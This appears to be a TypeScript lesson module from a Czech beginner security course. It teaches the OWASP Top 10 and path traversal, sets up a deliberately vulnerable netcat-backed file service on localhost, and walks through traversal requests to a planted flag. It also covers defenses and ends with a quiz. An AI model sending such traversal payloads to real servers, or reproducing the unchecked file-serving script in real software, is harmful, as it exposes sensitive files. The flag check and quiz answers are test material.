import type { Module } from '../types'

/* ÚROVEŇ 3 — Kápo · Modul 1: Webové zranitelnosti (OWASP) */
const WEB_SETUP =
  `mkdir -p /tmp/www; echo "Vitejte na webu SluzbaX" > /tmp/www/index; echo "FLAG-0HERO-WEB-TRAVERSAL" > "$HOME/tajne.txt"; printf '#!/bin/sh\\nread REQ\\nset -- $REQ\\nF=$2\\ncat "/tmp/www$F" 2>/dev/null || echo "404 nenalezeno"\\n' > "$HOME/web.sh"; chmod +x "$HOME/web.sh"`

export const l3module1: Module = {
  id: 'l3-m1',
  level: 3,
  title: 'Modul 1 · Webové zranitelnosti',
  blurb: 'OWASP Top 10 v kostce a první reálný útok na web — čtení souborů přes cestu.',
  lessons: [
    {
      id: 'l3-m1-owasp',
      level: 3,
      moduleId: 'l3-m1',
      title: 'OWASP Top 10 a path traversal',
      subtitle: 'Modul 1 · Webové zranitelnosti',
      minutes: 12,
      schema: 'owasp',
      cards: [
        {
          heading: 'OWASP Top 10 — mapa nejčastějších děr',
          body: [
            '**OWASP Top 10** je seznam nejčastějších a nejnebezpečnějších webových zranitelností. Patří tam třeba: chybné řízení přístupu (**Broken Access Control**), **injection** (SQL/command), chybná konfigurace, zranitelné komponenty, slabá autentizace.',
            'Nemusíš je umět zpaměti — stačí vědět, že existují, a umět je hledat. Dneska si vyzkoušíš jednu klasiku: **path traversal** (čtení souborů mimo povolenou složku).',
          ],
        },
        {
          heading: 'Path traversal',
          body: [
            'Když web bere jméno souboru od uživatele a neošetří ho, můžeš `../` (o složku výš) utéct ven z webové složky a číst, co nemáš — třeba konfiguráky nebo hesla. `GET /../../etc/passwd` je učebnicový příklad.',
            'Postavíme ti zranitelnou cvičnou službu na `127.0.0.1:8080`. Normálně vrací stránky z `/tmp/www`, ale přes `../` z ní utečeš k tajnému souboru.',
          ],
        },
      ],
      why: [
        'Path traversal a chybné řízení přístupu patří k nejčastějším reálným dírám. Často stačí jedna neošetřená cesta a útočník čte citlivé soubory serveru.',
      ],
      defense: [
        'Nikdy nedůvěřuj vstupu. Jména souborů ověřuj proti seznamu povolených, zahazuj `../`, a drž citlivé soubory mimo dosah webu. Princip: vstup = nepřítel, dokud ho neověříš.',
      ],
      exercise: {
        id: 'ex-l3-traversal',
        title: 'Uteč ven přes ../',
        brief: [
          'Nastartuj zranitelnou web službu a nejdřív si vyzkoušej normální stránku. Pak přes `../` utíkni z webové složky a přečti tajný soubor. Spouštěj příkazy po jednom.',
        ],
        commands: [
          { cmd: 'nc -lk -p 8080 -e ~/web.sh &', note: 'Zranitelná web služba na portu 8080.' },
          { cmd: `printf 'GET /index\\n' | nc -w 2 127.0.0.1 8080`, note: 'Normální požadavek — veřejná stránka.' },
          { cmd: `printf 'GET /../../home/user/tajne.txt\\n' | nc -w 2 127.0.0.1 8080 | tee ~/uloveno.txt`, note: 'Path traversal — útěk ven k tajnému souboru.' },
          { cmd: 'cat ~/uloveno.txt', note: 'Měl bys mít vlajku.' },
        ],
        hints: [
          'Nejdřív spusť službu (první příkaz), pak posílej požadavky.',
          '`../` tě posune o složku výš. Z /tmp/www se dostaneš ke /home/user/tajne.txt.',
        ],
        setup: WEB_SETUP,
        check: 'grep -q "FLAG-0HERO-WEB-TRAVERSAL" "$HOME/uloveno.txt" 2>/dev/null',
        successMessage: 'Utekl jsi z webové složky a přečetl tajný soubor — reálný path traversal. Takhle se čtou konfiguráky serverů.',
      },
      quiz: {
        questions: [
          {
            q: 'Co je path traversal?',
            choices: [
              { text: 'Čtení souborů mimo povolenou složku přes ../ v neošetřené cestě', correct: true, explain: 'Přesně — útěk ven z webové složky.' },
              { text: 'Mazání webu', correct: false, explain: 'Ne.' },
              { text: 'Zrychlení načítání', correct: false, explain: 'Ne.' },
            ],
          },
          {
            q: 'Jak se path traversal brání?',
            choices: [
              { text: 'Ověřovat vstup, zahazovat ../, držet citlivé soubory mimo web', correct: true, explain: 'Ano — vstup je nepřítel, dokud ho neověříš.' },
              { text: 'Rychlejším serverem', correct: false, explain: 'Nesouvisí.' },
              { text: 'Nedá se bránit', correct: false, explain: 'Dá — ošetřením vstupu.' },
            ],
          },
        ],
      },
    },
  ],
}
